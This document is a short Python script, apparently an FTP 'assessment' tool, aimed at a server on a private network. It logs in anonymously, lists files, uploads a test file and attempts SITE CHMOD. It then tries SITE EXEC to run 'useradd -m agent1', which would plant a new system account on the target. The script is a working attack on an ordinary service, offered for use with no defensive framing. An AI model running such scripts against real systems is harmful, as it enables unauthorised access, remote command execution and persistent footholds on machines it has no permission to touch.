```python
#!/usr/bin/env python3
import ftplib, sys, os, traceback

HOST = "192.168.1.33"
USER = "anonymous"
PASS = "anonymous"
OUTPUT = "/tmp/ftp_assessment_output.txt"

def log(msg):
    with open(OUTPUT, "a") as f:
        f.write(msg + "\n")

def main():
    try:
        log("[*] Connecting to FTP server %s" % HOST)
        ftp = ftplib.FTP(HOST, timeout=15)
        log("[+] Banner: " + ftp.getwelcome())

        log("[*] Logging in as anonymous")
        resp = ftp.login(USER, PASS)
        log("[+] Login response: " + resp)

        log("[*] Current working directory")
        cwd = ftp.pwd()
        log("[+] PWD: " + cwd)

        log("[*] Listing directory (NLST)")
        files = ftp.nlst()
        log("[+] Directory listing: " + ", ".join(files))

        # Ensure a test file exists locally
        test_local = "/tmp/test.txt"
        with open(test_local, "w") as f:
            f.write("TESTUPLOAD")

        log("[*] Uploading test.txt")
        with open(test_local, "rb") as f:
            resp = ftp.storbinary("STOR test.txt", f)
        log("[+] Upload response: " + resp)

        log("[*] Listing directory after upload")
        files = ftp.nlst()
        log("[+] Directory after upload: " + ", ".join(files))

        # Attempt to change permissions (CHMOD) – many vsftpd configs reject this
        log("[*] Attempting SITE CHMOD 755 test.txt")
        try:
            resp = ftp.sendcmd("SITE CHMOD 755 test.txt")
            log("[+] CHMOD response: " + resp)
        except ftplib.error_perm as e:
            log("[-] CHMOD failed: " + str(e))

        # Attempt to execute a command to add user agent1
        log("[*] Attempting SITE EXEC to add user agent1")
        try:
            resp = ftp.sendcmd("SITE EXEC /usr/sbin/useradd -m agent1")
            log("[+] EXEC response: " + resp)
        except ftplib.error_perm as e:
            log("[-] EXEC failed (likely not supported or insufficient privileges): " + str(e))

        ftp.quit()
        log("[*] FTP session closed")
    except Exception as e:
        log("[-] Exception occurred: " + traceback.format_exc())

if __name__ == "__main__":
    # Clear previous output
    if os.path.exists(OUTPUT):
        os.remove(OUTPUT)
    main()
```

**